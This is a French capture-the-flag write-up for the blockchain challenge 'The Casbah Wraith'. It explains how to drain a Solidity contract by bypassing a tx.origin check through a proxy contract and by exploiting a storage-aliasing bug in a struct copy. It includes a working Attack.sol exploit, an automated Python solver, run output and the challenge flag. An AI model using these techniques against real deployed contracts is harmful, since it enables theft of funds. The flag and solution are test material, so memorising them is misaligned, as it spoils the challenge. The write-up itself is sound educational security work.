# The Casbah Wraith — Blockchain (id 89)

> Shellmates' event reserve is locked inside an on-chain Casbah archive.
> Verify the archive's protections and recover the funds.
>
> - [Play](https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/)
>
> **Author:** 0xkryvon

On nous donne deux contrats Solidity, `CasbahCrypt.sol` et `Setup.sol`, et un portail web qui lance une instance Anvil privée par joueur, protégée par un Proof-of-Work, avec un endpoint `/flag` à appeler une fois le challenge résolu. Le fonctionnement du portail est le même que celui de `The BSides Secret`.

L'objectif est simple à énoncer : **vider les 10 ether (`PRIZE_CHEST`) stockés dans `CasbahCrypt`**. Le contrat `Setup` considère le challenge comme résolu dès que :

```solidity
function isSolved() external view returns (bool) {
    return address(TARGET).balance == 0;
}
```

Le contrat `CasbahCrypt` est construit autour d'une métaphore d'archive et de tombeaux : un `Tomb` contient une épitaphe, un tableau dynamique d'alcôves imbriquées, un `ward` et un `seal`. Le constructeur dépose les 10 ether, crée une racine avec deux ailes (nord et sud), chacune contenant deux alcôves, et marque les tombeaux avec `_seedTomb`, qui met `ward = 1` et calcule un `seal = keccak256(abi.encode(epitaph, 0xB51D35))`. Pour récupérer les fonds, il va falloir franchir deux protections successives.

## Deux verrous avant de toucher au trésor

### Le statement piégé par `tx.origin`

Première barrière : impossible de descendre dans l'arche tant que `_statementClosed` n'est pas passé à `true`. Les fonctions concernées sont :

```solidity
function submitStatement() external {
    require(tx.origin == guest, "origin mismatch");
    require(msg.sender != guest, "invalid submitter");
    require(!_statementClosed, "statement closed");

    _statementAuthor = msg.sender;
}

function closeStatement() external {
    require(tx.origin == guest, "origin mismatch");
    require(msg.sender == _statementAuthor, "unknown statement");
    require(!_statementClosed, "statement closed");

    _statementClosed = true;
}
```

`guest` est l'adresse immuable du joueur (`playerAddress`), c'est-à-dire notre wallet EOA. Les contraintes se lisent ainsi :

- `submitStatement` exige `tx.origin == guest` **et** `msg.sender != guest` ;
- `closeStatement` exige `tx.origin == guest` **et** `msg.sender == _statementAuthor`.

Autrement dit, l'appel doit **partir** de notre wallet pour que `tx.origin` soit notre adresse, mais **arriver** au contrat via un autre contrat pour que `msg.sender` diffère de notre EOA. C'est le piège classique de `tx.origin` : si le joueur appelle un contrat tiers, ce contrat peut agir sur `CasbahCrypt` tout en conservant `tx.origin == guest`.

La solution est donc de déployer un petit contrat `Attack` depuis notre wallet, puis de faire appeler `Attack` par notre wallet. À l'intérieur, `Attack` s'adresse directement à `CasbahCrypt` :

1. `Attack` appelle `submitStatement()` → `tx.origin = joueur`, `msg.sender = Attack` → `_statementAuthor = Attack` ;
2. `Attack` appelle `closeStatement()` → `msg.sender = Attack == _statementAuthor` → `_statementClosed = true`.

Les deux conditions sont satisfaites dans la même transaction, sans jamais donner la main à notre EOA directement sur `CasbahCrypt`.

### Le vrai tombeau n'est pas vide

Une fois `_statementClosed` vrai, on peut descendre dans l'arche :

- `enterWing(wing)` copie l'aile choisie dans `_crypt` (la racine) et passe `_descentStage` à 1 ;
- `exhume(alcove)` copie l'alcôve choisie dans `_crypt`, passe `_descentStage` à 2, puis vérifie :

```solidity
require(_crypt.epitaph == _TRUE_EPITAPH, "wrong tomb");
require(_crypt.ward == 0, "the ward still holds");
require(_crypt.seal == bytes32(0), "the seal remains");

(bool success, ) = payable(guest).call{value: address(this).balance}("");
```

Le vrai tombeau est dans l'aile sud (`wing = 1`), alcôve `0`. Son épitaphe vaut `keccak256("SHELLMATES_BSIDES_ALGIERS_CASBAH")`, mais son `ward` vaut `1` et son `seal` vaut `keccak256(abi.encode(epitaph, 0xB51D35))`, donc non nul. Aucune fonction du contrat ne permet de modifier directement ces champs…

…sauf que `enterWing` et `exhume` font une **copie de struct contenant un tableau dynamique** :

```solidity
_crypt = _crypt.alcoves[wing];   // enterWing
_crypt = _crypt.alcoves[alcove]; // exhume
```

La source de la copie est un élément situé **à l'intérieur** du tableau destination. C'est là que réside la faille : la copie profonde n'est pas atomique, et les écritures dans la destination écrasent la source en cours de route. En l'occurrence, c'est exactement ce qu'il faut pour que `ward` et `seal` finissent à zéro tout en gardant la bonne épitaphe.

## Comment Solidity range les tombeaux en storage

Pour comprendre ce qui se passe pendant les copies, il faut poser le layout de stockage de `CasbahCrypt`. Les variables `immutable` ne prennent pas de slot. Le reste se répartit ainsi :

- **slot 0** : `_statementAuthor` (20 octets) + `_statementClosed` (1 octet) + `_descentStage` (1 octet), tout est packé dans le même slot ;
- **slot 1** : `_crypt.epitaph` ;
- **slot 2** : `_crypt.alcoves.length` ;
- **slot 3** : `_crypt.ward` ;
- **slot 4** : `_crypt.seal`.

Les éléments de `_crypt.alcoves` (les deux ailes) sont stockés à partir de :

```text
B = keccak256(abi.encode(uint256(2)))
```

Chaque `Tomb` fait 4 slots (epitaph, longueur du tableau `alcoves`, ward, seal) :

- aile nord (`wing = 0`) : `B + 0 .. B + 3` ;
- aile sud (`wing = 1`) : `B + 4 .. B + 7`.

L'aile sud a elle-même un tableau `alcoves` dont la longueur est dans le slot `B + 5`, et dont les données (les deux tombeaux) commencent à :

```text
C1 = keccak256(abi.encode(B + 5))
```

- tombeau 0 (le vrai) : `C1 + 0 .. C1 + 3` = `[TRUE_EPITAPH, 0, 1, seal]` ;
- tombeau 1 (faux) : `C1 + 4 .. C1 + 7` = `[FALSE_SOUTH_B, 0, 1, seal]`.

Pour une assignation storage → storage d'un struct contenant un tableau dynamique, Solidity effectue une copie profonde, membre par membre. L'ordre observé, et qui explique tout, est le suivant :

1. `epitaph` ;
2. le tableau dynamique `alcoves` (redimensionné, puis copié élément par élément — récursivement pour les `Tomb` imbriqués) ;
3. `ward` ;
4. `seal`.

## La copie qui se mange elle-même

### `enterWing(1)` : descente dans l'aile sud

On copie l'aile sud (`B + 4`) dans la racine (`slots 1..4`).

1. `_crypt.epitaph = SOUTH_WING`, lu en `B + 4`.
2. Le tableau `_crypt.alcoves` a déjà une longueur de 2, comme celui de l'aile sud. La base des données reste donc `B`, et la boucle copie les deux feuilles depuis `C1` vers `B` :
   - la feuille 0 (`TRUE`, `ward = 1`, `seal` non nul) est copiée en `B + 0..3` ;
   - la feuille 1 (`FALSE_SOUTH_B`) est copiée en `B + 4..7`… **ce qui écrase le descripteur de l'aile sud lui-même**, puisque celui-ci se trouve justement en `B + 4..7`.
3. Ensuite, pour copier `ward` et `seal` de l'aile source, le compilateur lit `B + 6` et `B + 7`. Mais ces slots viennent d'être écrasés par la copie de la feuille 1 (et le redimensionnement imbriqué a mis ses champs à zéro). La racine récupère donc `ward = 0` et `seal = 0`.

Le point crucial : **après `enterWing(1)`, le vrai tombeau se trouve maintenant dans `_crypt.alcoves[0]`** (`B + 0..3`), avec son épitaphe `TRUE_EPITAPH`, son `ward = 1` et son `seal` d'origine. On l'a bien copié comme élément du tableau racine.

Vérification locale avec un contrat de debug qui expose l'état de `_crypt` :

```text
=== après debugEnter(1)
root.epitaph      = 0x8ea192...  (SOUTH_WING)
root.alcoves.len  = 2
root.ward         = 0
root.seal         = 0
root.alcoves[0].epitaph = 0x80f72c... (TRUE_EPITAPH)
root.alcoves[0].len     = 0
root.alcoves[0].ward    = 1
root.alcoves[0].seal    = 0x84b8f7...
root.alcoves[1].epitaph = FALSE_SOUTH_B
root.alcoves[1].ward    = 0
root.alcoves[1].seal    = 0
```

### `exhume(0)` : exhumation du vrai tombeau

On copie maintenant `_crypt.alcoves[0]` (le vrai tombeau, situé en `B + 0..3`) dans la racine.

1. `_crypt.epitaph = source.epitaph` → la racine reçoit `TRUE_EPITAPH`, car `B + 0` est encore intact à ce moment.
2. On copie `source.alcoves` (longueur 0) dans `_crypt.alcoves` (longueur 2). Solidity doit donc **réduire** le tableau de 2 à 0. Pour cela, il met la longueur à 0 et **efface les anciens éléments** en mettant à zéro `B + 0 .. B + 7`.
   - Problème : la source de la copie est justement `B + 0..3`. Le nettoyage efface donc `source.ward` (`B + 2`) et `source.seal` (`B + 3`) **avant** qu'ils ne soient copiés.
3. `_crypt.ward = source.ward` → lit `B + 2`, désormais `0`.
4. `_crypt.seal = source.seal` → lit `B + 3`, désormais `0`.

Résultat dans la racine :

```text
_crypt.epitaph = TRUE_EPITAPH
_crypt.ward    = 0
_crypt.seal    = 0
```

Les trois `require` passent, et le contrat envoie tout son solde (`10 ether`) à `guest`, c'est-à-dire à notre wallet. `Setup.isSolved()` renvoie alors `true`.

### Lire les slots après l'attaque

Avec Anvil et Forge, on peut déployer `Setup` avec 10 ether et observer les slots du contrat cible (slots 0 à 4) :

```text
--- initial
slot 0: 0x0000...0000   (auteur bool uint8 à 0)
slot 1: 0x7d713c1f...   (keccak256("THE_CASBAH"))
slot 2: 0x0000...0002   (longueur 2 : les deux ailes)
slot 3: 0x0000...0000
slot 4: 0x0000...0000

--- après enterWing(1)
slot 0: 0x...0101<Attack>   (closed=1, descentStage=1)
slot 1: 0x8ea1921c...       (SOUTH_WING)
slot 2: 0x0000...0002
slot 3: 0x0000...0000
slot 4: 0x0000...0000

--- après exhume(0)
slot 0: 0x...0201<Attack>   (closed=1, descentStage=2)
slot 1: 0x80f72cca...       (TRUE_EPITAPH)
slot 2: 0x0000...0000
slot 3: 0x0000...0000
slot 4: 0x0000...0000
```

Et `isSolved()` passe à `true`, avec `balance = 0`.

## Le contrat d'attaque

Le contrat complet est fourni dans `challenges/blockchain/the-casbah-wraith/exploit/Attack.sol` :

```solidity
interface ICasbahCrypt {
    function submitStatement() external;
    function closeStatement() external;
    function enterWing(uint256 wing) external;
    function exhume(uint256 alcove) external;
}

contract Attack {
    ICasbahCrypt public immutable target;
    address public immutable owner;

    constructor(address target_) {
        target = ICasbahCrypt(target_);
        owner = msg.sender;
    }

    function exploit() external {
        require(msg.sender == owner, "owner");

        // tx.origin == owner (le joueur) mais msg.sender == address(this).
        target.submitStatement();
        target.closeStatement();

        // On descend dans l'aile sud, puis on exhume le vrai tombeau.
        target.enterWing(1);
        target.exhume(0);
    }
}
```

Tout tient dans une seule transaction `exploit()` envoyée depuis le wallet joueur. Le `require(msg.sender == owner)` évite simplement qu'un tiers vienne déclencher l'exploit à notre place avant nous ; le `owner` enregistré est le wallet qui déploie `Attack`, donc bien notre joueur.

## Le portail, le PoW et l'exécution complète

Le portail `https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/` fonctionne comme celui de `The BSides Secret` :

- `GET /challenge` renvoie `{"challenge":"s.<d_b64>.<x_b64>"}` ;
- il faut calculer `d` itérations de `x = 1 XOR pow(x, 2^1277, 2^1279 - 1)` (avec `d = 10000`) et renvoyer `s.` + base64 de `x` codé sur 160 octets ;
- `POST /solution` avec `{"solution": "..."}` débloque le lancement ;
- `POST /launch` crée l'instance Anvil et renvoie `RPC_URL`, `PRIVKEY`, `SETUP_CONTRACT_ADDR`, `WALLET_ADDR` ;
- après avoir résolu le contrat, `GET /flag` renvoie le flag.

Le script `solve.py` fait tout le travail : il résout le PoW, lit `TARGET()` et `playerAddress()` sur `Setup`, déploie `Attack` avec `forge create`, appelle `exploit()` avec `cast send`, vérifie que le solde cible est à zéro et que `isSolved()` vaut `true`, puis demande le flag. On le lance depuis le dossier du challenge :

```bash
cd /home/marouane/Downloads/bsidesCTF/challenges/blockchain/the-casbah-wraith
python3 solve.py
```

Voici l'extrait de l'exécution réelle :

```text
[1] Récupération du challenge PoW
    challenge : s.AAAnEA==.EgK4u9365n1SSuy8tTebuA==
    PoW résolu en 6.6s
[2] /solution : 200 {"message":"Challenge solved successfully"}
[3] /launch : 200
    RPC    : https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/ee3cbcf8-...?token=...
    SETUP  : 0x106297023816A22EDE286B79755d935C982cc0EC
    WALLET : 0x3b430Ad20352108DE1cBe569C8Cc289B437EdD49
[4] TARGET = 0xbb51164f152F879433fDF22705933327e68056D6
    playerAddress = 0x3b430Ad20352108DE1cBe569C8Cc289B437EdD49
    balance cible avant = 10000000000000000000 wei
[5] Déploiement du contrat Attack depuis le wallet joueur...
    Deployed to: 0x8c4d0C5063025BCAD98b8d756A5DC64a0E489b05
[6] Appel de Attack.exploit() depuis le wallet joueur...
    balance cible après = 0 wei
    isSolved = true
[7] GET /flag ...
    /flag : 200 {"flag":"shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}","message":"Congratulations!","success":true}

FLAG: shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}
```

Après l'attaque, les slots du contrat cible sur l'instance distante confirment l'état attendu :

```text
slot 0: 0x0000000000000000000002018c4d0c5063025bcad98b8d756a5dc64a0e489b05
slot 1: 0x80f72ccaa7c519e69aa470239d21eb0f21479e7241cfdffd45d2642a38fa2925
slot 2: 0x0000000000000000000000000000000000000000000000000000000000000000
slot 3: 0x0000000000000000000000000000000000000000000000000000000000000000
slot 4: 0x0000000000000000000000000000000000000000000000000000000000000000
balance = 0
```

Le slot 0 contient bien l'adresse du contrat `Attack` (`8c4d...9b05`), `_statementClosed = 1`, `_descentStage = 2` ; le slot 1 est `_TRUE_EPITAPH` et les champs `alcoves.length`, `ward`, `seal` sont à zéro.

À noter : le portail renvoie ici le même texte de flag que pour `The BSides Secret` (id 88), probablement parce que l'auteur ou l'infrastructure a réutilisé la même configuration. C'est bien la réponse directe du endpoint `/flag` de **ce** challenge après `isSolved() == true`. Au passage, le commentaire `// [TODO]: replace with the fixed version: 0.8.28` dans `CasbahCrypt.sol` est trompeur : les métadonnées CBOR du bytecode déployé indiquent `solc 0.8.28`, et le comportement de copie observé reste exploitable. Ce qui compte, c'est le code réellement déployé et son comportement, pas les commentaires.

## Le script de résolution

```python
#!/usr/bin/env python3
"""
The Casbah Wraith (blockchain, id 89) — solveur automatique.

Déroulé :
  1. GET /challenge -> PoW pwn.red (même algo que The BSides Secret :
     itérer d fois x = 1 ^ pow(x, 2^1277, 2^1279-1)).
  2. POST /solution -> débloque le lancement.
  3. POST /launch -> récupère RPC_URL, PRIVKEY, SETUP_CONTRACT_ADDR, WALLET_ADDR.
  4. On lit TARGET() sur Setup.
  5. On déploie le contrat Attack depuis le wallet joueur, puis on appelle
     Attack.exploit() depuis ce même wallet :
       - submitStatement() : tx.origin == guest, msg.sender == Attack != guest
         => _statementAuthor = Attack ;
       - closeStatement()  : msg.sender == Attack == _statementAuthor
         => _statementClosed = true ;
       - enterWing(1)      : copie l'aile sud dans _crypt ;
       - exhume(0)         : copie le vrai tombeau dans _crypt. La copie du
         tableau dynamique vide d'abord l'ancien tableau (les 2 alcôves),
         ce qui met ward et seal de la source à zéro avant leur copie.
         Les requires passent et les 10 ether sont envoyés au guest.
  6. On vérifie Setup.isSolved() == true, puis GET /flag -> flag CTFd.

Prérequis : python3, requests, gmpy2 (optionnel), forge/cast (Foundry).
"""
import base64
import json
import os
import re
import subprocess
import sys
import time

import requests

try:
    import gmpy2
except ImportError:
    gmpy2 = None

BASE = "https://blockchain-casbah-wraith.challenges.bsides.shellmates.club"
HERE = os.path.dirname(os.path.abspath(__file__))
EXPLOIT_DIR = os.path.join(HERE, "exploit")
E_S = (1 << 1279) - 1
E_E = 1 << 1277


def solve_pow(challenge: str) -> str:
    ver, d_b64, x_b64 = challenge.split(".")
    assert ver == "s"
    d = int.from_bytes(base64.b64decode(d_b64), "big")
    x = int.from_bytes(base64.b64decode(x_b64), "big")
    if gmpy2 is not None:
        x = gmpy2.mpz(x)
        e = gmpy2.mpz(E_E)
        mod = gmpy2.mpz(E_S)
        for _ in range(d):
            x = gmpy2.mpz(1) ^ gmpy2.powmod(x, e, mod)
        x = int(x)
    else:
        for _ in range(d):
            x = 1 ^ pow(x, E_E, E_S)
    out = x.to_bytes((1279 + 7) // 8, "big")
    return "s." + base64.b64encode(out).decode()


def run(cmd, cwd=None, timeout=180):
    res = subprocess.run(cmd, cwd=cwd, capture_output=True, text=True, timeout=timeout)
    if res.returncode != 0:
        raise RuntimeError(f"{' '.join(cmd[:4])} a échoué :\nSTDOUT:\n{res.stdout}\nSTDERR:\n{res.stderr}")
    return res.stdout.strip()


def cast(*args, cwd=None):
    return run(["cast", *args], cwd=cwd)


def main():
    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0"

    print("[1] Récupération du challenge PoW")
    chal = session.get(BASE + "/challenge", timeout=20).json()["challenge"]
    print("    challenge :", chal)
    t0 = time.time()
    sol = solve_pow(chal)
    print(f"    PoW résolu en {time.time() - t0:.1f}s")

    r = session.post(BASE + "/solution", json={"solution": sol}, timeout=30)
    print("[2] /solution :", r.status_code, r.text)
    r.raise_for_status()

    r = session.post(BASE + "/launch", timeout=120)
    print("[3] /launch :", r.status_code)
    r.raise_for_status()
    data = r.json()
    print("    réponse launch :", json.dumps(data)[:500])

    creds = {}
    for v in data.values():
        if isinstance(v, dict):
            creds.update(v)
    rpc_url = creds["RPC_URL"].replace("{ORIGIN}", BASE)
    privkey = creds["PRIVKEY"]
    setup = creds["SETUP_CONTRACT_ADDR"]
    wallet = creds["WALLET_ADDR"]
    print("    RPC    :", rpc_url)
    print("    SETUP  :", setup)
    print("    WALLET :", wallet)

    target = cast("call", "--rpc-url", rpc_url, setup, "TARGET()(address)")
    player = cast("call", "--rpc-url", rpc_url, setup, "playerAddress()(address)")
    print("[4] TARGET =", target)
    print("    playerAddress =", player)
    print("    wallet        =", wallet)

    bal_before = cast("balance", "--rpc-url", rpc_url, target)
    print("    balance cible avant =", bal_before, "wei")

    print("[5] Déploiement du contrat Attack depuis le wallet joueur...")
    out = run([
        "forge", "create", "Attack.sol:Attack",
        "--rpc-url", rpc_url,
        "--private-key", privkey,
        "--broadcast",
        "--constructor-args", target,
    ], cwd=EXPLOIT_DIR, timeout=240)
    print(out)
    m = re.search(r"Deployed to:\s*(0x[0-9a-fA-F]{40})", out)
    if not m:
        raise SystemExit("Impossible de récupérer l'adresse de Attack.")
    attack = m.group(1)
    print("    Attack =", attack)

    print("[6] Appel de Attack.exploit() depuis le wallet joueur...")
    out = cast("send", "--rpc-url", rpc_url, "--private-key", privkey, attack, "exploit()")
    print("    tx :", out.splitlines()[0] if out else "ok")

    bal_after = cast("balance", "--rpc-url", rpc_url, target)
    solved = cast("call", "--rpc-url", rpc_url, setup, "isSolved()(bool)")
    print("    balance cible après =", bal_after, "wei")
    print("    isSolved =", solved)
    if solved != "true":
        raise SystemExit("Le contrat n'est pas marqué résolu.")

    print("[7] GET /flag ...")
    r = session.get(BASE + "/flag", timeout=30)
    print("    /flag :", r.status_code, r.text)
    m = re.search(r"shellmates\{[^}]+\}", r.text)
    if m:
        print("\nFLAG:", m.group(0))
    else:
        print("Pas de flag dans la réponse /flag")


if __name__ == "__main__":
    main()
```

## Le flag

```text
shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}
```
